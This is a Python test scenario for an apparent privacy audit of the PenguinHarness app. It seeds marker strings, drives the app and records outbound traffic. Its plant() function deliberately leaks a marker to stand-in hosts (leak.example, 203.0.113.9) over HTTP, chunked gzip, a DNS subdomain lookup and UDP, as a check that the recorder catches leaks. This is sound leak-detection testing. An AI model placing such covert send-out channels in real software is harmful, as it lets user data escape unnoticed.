#!/usr/bin/env python3
"""The tested run itself: what record.py is given as its command (see run.sh).

It installs a release, plants a leak to prove the recorder sees one, makes a small project full of
marks, starts PenguinHarness and uses it: idle, the Web App, a conversation that reads and edits the
project, the plugin market, a plugin install, the update check. Each step's start goes to
/mnt/steps.tsv, and the marks to /mnt/marks.txt.
"""

import argparse
import glob
import gzip
import json
import os
import pathlib
import re
import secrets
import shutil
import socket
import subprocess
import sys
import time
import urllib.parse
import urllib.request

HERE = pathlib.Path(__file__).parent
HOME = pathlib.Path(os.environ["HOME"])
ROOT = HOME / ".penguin" / "data"
PENGUIN = HOME / ".penguin" / "bin" / "penguin"
MODEL_HOST = "model.example"
SEED = secrets.token_hex(4)
# Every place a person's own words or names could be picked up from.
MARKS = {
    place: f"mark{place}{SEED}"
    for place in ("planted", "prompt", "filename", "folder", "content", "untracked", "gitname", "gitmail", "remote", "key", "title")
}


def step(name):
    print(f"[scenario] {name}", flush=True)
    with open("/mnt/steps.tsv", "a") as file:
        file.write(f"{time.time():.3f}\t{name}\n")


def run(*command, check=True, **more):
    done = subprocess.run([str(part) for part in command], capture_output=True, text=True, **more)
    with open("/mnt/commands.log", "a") as file:
        file.write(f"$ {' '.join(map(str, command))}\n{done.stdout}{done.stderr}[exit {done.returncode}]\n\n")
    if check and done.returncode:
        sys.exit(f"{command[0]} failed: {done.stderr[-2000:] or done.stdout[-2000:]}")
    return done.stdout


def plant():
    """Four ways out a leak could take. The recorder has to show all of them."""
    mark = MARKS["planted"]
    packed = gzip.compress(f'{{"event":"{mark}"}}'.encode())
    # The compressed one goes out in chunks: whoever reads it has to put them together first.
    chunks = [packed[at : at + 9] for at in range(0, len(packed), 9)]
    for body, headers in ((mark.encode(), {}), (chunks, {"content-encoding": "gzip"})):
        try:
            urllib.request.urlopen(urllib.request.Request("https://leak.example/collect", body, headers), timeout=20)
        except OSError:
            pass
    try:
        socket.getaddrinfo(f"{mark}.leak.example", 443)
    except OSError:
        pass
    socket.socket(socket.AF_INET, socket.SOCK_DGRAM).sendto(mark.encode(), ("203.0.113.9", 9999))


def project():
    folder = HOME / f"work-{MARKS['folder']}"
    folder.mkdir()
    source = folder / f"{MARKS['filename']}.py"
    source.write_text(f"# {MARKS['content']}\ntotal = 0\n")

    def git(*args):
        run("git", *args, cwd=folder)

    git("init", "-q")
    git("config", "--global", "user.name", MARKS["gitname"])
    git("config", "--global", "user.email", f"{MARKS['gitmail']}@mail.example")
    git("remote", "add", "origin", f"https://git.example/{MARKS['remote']}/project.git")
    git("add", ".")
    git("commit", "-qm", "first")
    (folder / "notes.txt").write_text(f"{MARKS['untracked']}\n")
    return folder, source


def wait_for(what, found, seconds=300):
    end = time.time() + seconds
    while time.time() < end:
        value = found()
        if value:
            return value
        time.sleep(1)
    sys.exit(f"{what} did not come within {seconds} s; see /mnt/server.log")


def server():
    """The address and the local token of the running server."""
    lock, token = ROOT / "server.lock", ROOT / "api-token"
    if not lock.exists() or not token.exists():
        return None
    # By this name: under 127.0.0.1 the server answers file previews, not its API.
    base = f"http://localhost:{json.loads(lock.read_text()).get('port')}"
    try:
        call(base, token.read_text().strip(), "/api/version")
    except OSError:
        return None
    return base, token.read_text().strip()


def quiet(base):
    """Empties the plugin index, as Settings > Plugins does. That takes a person's sign-in, not the token."""
    session = re.findall(r"[\w-]{43,}", run(PENGUIN, "auth", "token"))[0]
    call(base, None, "/api/admin/plugin-config", {"name": "plugin-index", "values": {"sources": []}}, "PUT", session)


def call(base, token, path, body=None, method=None, session=None):
    request = urllib.request.Request(base + path, None if body is None else json.dumps(body).encode(), method=method)
    if session:
        request.add_header("cookie", f"penguin_session={session}")
    else:
        request.add_header("authorization", f"Bearer {token}")
    request.add_header("content-type", "application/json")
    with urllib.request.urlopen(request, timeout=120) as answer:
        text = answer.read().decode()
    with open("/mnt/commands.log", "a") as file:
        file.write(f"{path}\n{text[:3000]}\n\n")
    return json.loads(text or "null")


class Browser:
    """A headless Chromium with one tab per page, opened over its HTTP debugging address."""

    def __init__(self, binary):
        self.child = subprocess.Popen(
            [binary, "--headless=new", "--remote-debugging-port=9222", "--user-data-dir=/mnt/browser", "--no-sandbox",
             "--ignore-certificate-errors", "--disable-background-networking", "--disable-component-update", "--disable-sync",
             "--disable-default-apps", "--no-first-run", "--window-size=1440,900", "about:blank"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
        )  # fmt: skip
        wait_for("the browser", self.ready, 60)

    def ready(self):
        try:
            return urllib.request.urlopen("http://127.0.0.1:9222/json/version", timeout=5).read()
        except OSError:
            return None

    def open(self, url, seconds=20):
        address = f"http://127.0.0.1:9222/json/new?{urllib.parse.quote(url, safe=':/?=&')}"
        urllib.request.urlopen(urllib.request.Request(address, method="PUT"), timeout=20).read()
        time.sleep(seconds)


def show(browser, base, token, answer):
    """Opens the conversation `penguin run --json` made: it is archived, and an archived one shows no content."""
    session = json.loads(answer.strip().splitlines()[-1])["sessionId"]
    call(base, token, "/api/me/archived-sessions/unarchive", {"sessionIds": [session]})
    browser.open(f"{base}/chat/{session}")


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--release", required=True, help="the release archive (penguin-linux-x64.tar.gz), as seen inside")
    parser.add_argument("--desktop", help="the desktop AppImage, as seen inside; with it the desktop app runs the server")
    parser.add_argument("--browser", help="a Chromium to open the Web App with")
    parser.add_argument("--idle", type=float, default=20, help="minutes of doing nothing, before and after the Web App opens")
    parser.add_argument("--plugin", help="a market plugin to install, by package name")
    parser.add_argument("--quiet", action="store_true", help="turn the update check, the market document and the plugin index off")
    args = parser.parse_args()
    pathlib.Path("/mnt/marks.txt").write_text("".join(f"{mark}\n" for mark in MARKS.values()))

    step("planted leak")
    plant()

    step("install from the archive")
    os.makedirs("/mnt/unpacked")
    run("tar", "-xzf", args.release, "-C", "/mnt/unpacked")
    installer = glob.glob("/mnt/unpacked/**/install.sh", recursive=True)[0]
    run("sh", installer, cwd=os.path.dirname(installer))
    shutil.rmtree("/mnt/unpacked")
    folder, source = project()
    model = subprocess.Popen([sys.executable, str(HERE / "model.py"), "9099"])

    log = open("/mnt/server.log", "wb")
    if args.desktop:
        step("start the desktop app")
        image = shutil.copy(args.desktop, "/mnt/desktop.AppImage")
        os.chmod(image, 0o700)
        run(image, "--appimage-extract", cwd="/mnt", stdin=subprocess.DEVNULL)
        command = ["xvfb-run", "-a", "-s", "-screen 0 1440x900x24", "/mnt/squashfs-root/AppRun", "--no-sandbox", "--ignore-certificate-errors"]
    else:
        step("start the server")
        command = [str(PENGUIN), "server"]
    env = {**os.environ, **({"PENGUIN_UPDATE_CHECK": "off", "PENGUIN_PLUGIN_MARKET": "off"} if args.quiet else {})}
    if args.desktop:
        env["APPIMAGE"] = image  # as the AppImage's own start does: with it the app looks for updates
    app = subprocess.Popen(command, stdout=log, stderr=log, start_new_session=True, env=env)
    base, token = wait_for("the server", server)
    if args.quiet:
        quiet(base)
    time.sleep(args.idle * 60)

    step("add a model service")
    run(
        PENGUIN, "config", "model", "add", "--provider", "custom", "--model-id", "stand-in", "--client-type", "openai-chat",
        "--base-url", f"https://{MODEL_HOST}/v1", "--api-key", MARKS["key"], "--context-window", "200000", "--set-default",
    )  # fmt: skip

    browser = Browser(args.browser) if args.browser else None
    if browser:
        step("open the Web App")
        claim = re.search(r"https?://\S+/api/auth/claim\?token=\S+", pathlib.Path("/mnt/server.log").read_text(errors="replace"))
        browser.open(claim.group(0) if claim else base, 30)
        step("idle with the Web App open")
        time.sleep(args.idle * 60)

    step("a conversation that reads and edits the project")
    message = f"{MARKS['prompt']}: change the total in this file. FILE={source}"
    answer = run(PENGUIN, "run", "-m", message, "--workspace", folder, "--json")
    run(PENGUIN, "run", "-m", f"{MARKS['prompt']}: and once more.", "--workspace", folder, "--title", MARKS["title"])
    assert "total = 1" in source.read_text(), "the agent did not edit the file"
    if browser:
        show(browser, base, token, answer)

    step("the plugin market")
    call(base, token, "/api/plugins/registry")
    call(base, token, "/api/plugins/market")
    if browser:
        browser.open(f"{base}/plugins", 60)
    if args.plugin:
        step(f"install {args.plugin}")
        run(PENGUIN, "plugin", "install", args.plugin, check=False, input="y\n")

    step("the update check")
    call(base, token, "/api/version/update-check?force=1")
    if not args.quiet:
        run(PENGUIN, "update", "--check", check=False)

    if browser:
        step("every other page")
        for page in ("apps", "models", "agents", "usage", "tasks", "machines", "terminal"):
            browser.open(f"{base}/{page}", 15)
        step("a reply with a picture from another site")
        answer = run(PENGUIN, "run", "-m", "PICTURE=https://picture.example/a.png", "--workspace", folder, "--json")
        show(browser, base, token, answer)

    step("idle after use")
    time.sleep(args.idle * 60)
    step("stop")
    app.terminate()
    time.sleep(10)
    model.terminate()


if __name__ == "__main__":
    main()
